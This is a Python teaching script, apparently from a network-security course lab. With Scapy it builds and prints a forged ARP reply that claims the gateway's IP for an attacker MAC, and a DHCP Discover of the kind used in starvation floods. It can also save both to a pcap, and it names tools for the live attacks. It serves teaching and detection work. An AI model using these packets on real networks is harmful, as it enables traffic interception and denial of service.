#!/usr/bin/env python3
"""craft_arp.py — SHOW how a forged ARP reply and a DHCP Discover are built.

Educational illustrator for Week 14. It *constructs and prints* the exact
packets behind ARP spoofing and DHCP starvation so you can see the fields an
attacker forges — it does NOT send anything by default. The live attack in the
lab is done with the standard tools (arpspoof / bettercap / yersinia) against
your own host-only VMs only.

    python3 craft_arp.py                 # print the forged ARP reply + DHCP Discover
    python3 craft_arp.py --pcap out.pcap # also save them to a pcap (for arp_monitor.py)

LEGAL: build/inspect freely; only ever *send* L2 attack traffic on a lab you
own (the host-only 192.168.56.0/24). Never on a real network.
"""
import argparse
from scapy.all import ARP, Ether, IP, UDP, BOOTP, DHCP, RandMAC, wrpcap


def forged_arp(gateway_ip="192.168.56.1", attacker_mac="08:00:27:de:ad:be",
               victim_ip="192.168.56.30", victim_mac="08:00:27:00:00:30"):
    """A gratuitous/unsolicited ARP *reply* that lies: 'the gateway IP is at MY mac'."""
    # op=2 is 'is-at' (a reply). psrc = the IP we're impersonating (the gateway).
    # hwsrc = the attacker's MAC. Sent to the victim, it poisons the victim's cache.
    arp = ARP(op=2, psrc=gateway_ip, hwsrc=attacker_mac,
              pdst=victim_ip, hwdst=victim_mac)
    return Ether(src=attacker_mac, dst=victim_mac) / arp


def dhcp_discover(src_mac=None):
    """One of the thousands of DISCOVERs a starvation attack floods, each a new MAC."""
    mac = src_mac or str(RandMAC())
    macraw = bytes.fromhex(mac.replace(":", ""))
    return (Ether(src=mac, dst="ff:ff:ff:ff:ff:ff")
            / IP(src="0.0.0.0", dst="255.255.255.255")
            / UDP(sport=68, dport=67)
            / BOOTP(chaddr=macraw)
            / DHCP(options=[("message-type", "discover"), "end"]))


def main():
    ap = argparse.ArgumentParser(description="Show forged ARP + DHCP packets.")
    ap.add_argument("--pcap", help="also save the two packets to this pcap file")
    args = ap.parse_args()

    arp_pkt = forged_arp()
    dhcp_pkt = dhcp_discover(src_mac="02:11:22:33:44:55")

    print("=" * 70)
    print("FORGED ARP REPLY  (the ARP-spoofing lie)")
    print("  'is-at': the gateway IP 192.168.56.1 is at the ATTACKER's MAC")
    print("=" * 70)
    arp_pkt.show()

    print("\n" + "=" * 70)
    print("DHCP DISCOVER  (one of thousands a starvation attack floods)")
    print("  each uses a fresh random MAC to grab another lease from the pool")
    print("=" * 70)
    dhcp_pkt.show()

    if args.pcap:
        wrpcap(args.pcap, [arp_pkt, dhcp_pkt])
        print(f"\nsaved both packets to {args.pcap}")


if __name__ == "__main__":
    main()
